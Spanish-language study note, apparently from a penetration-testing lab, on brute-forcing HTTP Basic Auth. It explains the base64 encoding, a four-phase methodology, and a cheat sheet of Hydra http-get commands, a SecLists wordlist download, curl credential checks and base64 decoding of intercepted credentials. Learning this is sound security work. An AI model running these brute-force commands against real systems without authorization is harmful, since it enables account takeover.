---
tags:
  - bruteforce
  - http
  - hydra
---
## Conceptos Clave (TL;DR)

- Basic Auth es un mecanismo challenge-response: el servidor responde con `401 Unauthorized` y una cabecera `WWW-Authenticate`, forzando al navegador a pedir credenciales al usuario.
- Las credenciales se transmiten como `usuario:password` codificadas en Base64 dentro de la cabecera `Authorization: Basic <base64>`. **No es cifrado, es codificacion reversible**, lo que lo hace inherentemente inseguro sin HTTPS.
- El formato en la peticion HTTP es: `Authorization: Basic YWxpY2U6c2VjcmV0MTIz` (donde el valor Base64 se decodifica trivialmente).
- Al conocer el nombre de usuario, el ataque se reduce a un brute-force de contrasena unidimensional, lo cual es significativamente mas rapido.

## Herramientas Clave

|Herramienta|Proposito|
|---|---|
|**Hydra**|Brute-forcer de servicios de red. Modulo `http-get` para atacar endpoints protegidos con Basic Auth.|
|**SecLists**|Repositorio de wordlists. Se usa `2023-200_most_used_passwords.txt` como diccionario de contrasenas.|
|**curl**|Descargar la wordlist y, opcionalmente, probar credenciales manualmente contra el endpoint.|
|**base64** (CLI)|Decodificar/codificar credenciales Basic Auth para inspeccion manual.|

## Metodologia Paso a Paso

### Fase 1: Identificacion

1. Al acceder a un recurso protegido, el servidor devuelve un **HTTP 401 Unauthorized** con la cabecera `WWW-Authenticate: Basic realm="..."`.
2. Esto confirma que el endpoint usa **Basic Auth** y es candidato a brute-force con Hydra usando el modulo `http-get`.

### Fase 2: Preparacion del Ataque

1. Determinar si se conoce el **usuario**, la **contrasena**, o ninguno. Si se conoce el usuario, se ataca solo la contrasena (`-l`). Si no se conoce ninguno, se usan listas para ambos (`-L` y `-P`).
2. Seleccionar una **wordlist** adecuada. Empezar con listas pequenas y escalar si es necesario.
3. Identificar la **ruta** del recurso protegido (ej. `/`, `/admin`, `/protected`).
4. Identificar el **puerto** del servicio si no es el estandar 80/443.

### Fase 3: Ejecucion del Brute-Force

1. Ejecutar Hydra con el modulo `http-get`, apuntando a la IP, ruta y puerto correctos.
2. Hydra itera la wordlist enviando peticiones GET con la cabecera `Authorization: Basic <base64(user:passN)>` por cada intento.
3. Cuando el servidor responde con un codigo distinto a 401 (tipicamente 200 OK), Hydra reporta la credencial valida.

### Fase 4: Validacion

1. Usar las credenciales encontradas para autenticarse manualmente (navegador o curl) y confirmar el acceso al recurso.

## Cheat Sheet de Comandos

```bash
# Descargar la wordlist de las 200 contrasenas mas usadas de SecLists
curl -s -O https://raw.githubusercontent.com/danielmiessler/SecLists/56a39ab9a70a89b56d66dad8bdffb887fba1260e/Passwords/2023-200_most_used_passwords.txt
```

```bash
# Brute-force HTTP Basic Auth con usuario conocido
# -l <USER>          : usuario fijo (login unico, no lista)
# -P <WORDLIST>      : archivo con lista de contrasenas a probar
# <TARGET_IP>        : IP del objetivo
# http-get <PATH>    : modulo Hydra para HTTP GET + ruta del recurso protegido
# -s <PORT>          : puerto del servicio si NO es el 80 por defecto
hydra -l <USER> -P <WORDLIST> <TARGET_IP> http-get <PATH> -s <PORT>
```

```bash
# Ejemplo concreto con placeholders llenos
hydra -l basic-auth-user -P 2023-200_most_used_passwords.txt <TARGET_IP> http-get / -s 81
```

```bash
# Brute-force con lista de usuarios Y contrasenas (cuando no se conoce el usuario)
# -L <USER_LIST>  : archivo con lista de usuarios
# -P <WORDLIST>   : archivo con lista de contrasenas
hydra -L <USER_LIST> -P <WORDLIST> <TARGET_IP> http-get <PATH> -s <PORT>
```

```bash
# Validar credenciales manualmente con curl
# -u user:pass   : envia la cabecera Authorization Basic automaticamente
# -v             : modo verbose para ver las cabeceras de respuesta
curl -u <USER>:<PASSWORD> http://<TARGET_IP>:<PORT><PATH> -v
```

```bash
# Decodificar manualmente una cadena Basic Auth interceptada
echo 'YWxpY2U6c2VjcmV0MTIz' | base64 -d
# Output: alice:secret123
```

## "Gotchas" y Troubleshooting

- **Puerto no estandar**: El texto usa el puerto `81` en lugar del `80` por defecto. Siempre verificar el puerto real del servicio con un escaneo previo (nmap). Sin el flag `-s <PORT>`, Hydra apuntara al puerto 80 y el ataque fallara silenciosamente.
- **Ruta del recurso**: El modulo `http-get` requiere la ruta exacta del recurso protegido (ej. `/`, `/admin`, `/secret`). Si la ruta es incorrecta, Hydra puede no recibir el challenge 401 y no ejecutar el ataque correctamente.
- **Base64 != Cifrado**: Basic Auth solo codifica en Base64. Si se intercepta trafico HTTP (sin TLS), las credenciales son legibles en texto plano tras decodificar. Esto es relevante para ataques MitM, no solo brute-force.
- **Hilos por defecto**: Hydra usa 16 tareas paralelas (`max 16 tasks`). Si el servidor es inestable o tiene rate-limiting, reducir con `-t 4` o similar para evitar falsos negativos o bloqueos.
- **http-get vs http-post-form**: No confundir. `http-get` es especifico para Basic Auth via cabecera HTTP. Para formularios de login HTML (POST con body), se usa `http-post-form`, que tiene una sintaxis completamente diferente.
- **Wordlist correcta**: Empezar con listas pequenas (200-1000 entradas) y escalar. Listas muy grandes generan ruido, tiempo excesivo y posibles bloqueos de cuenta/IP.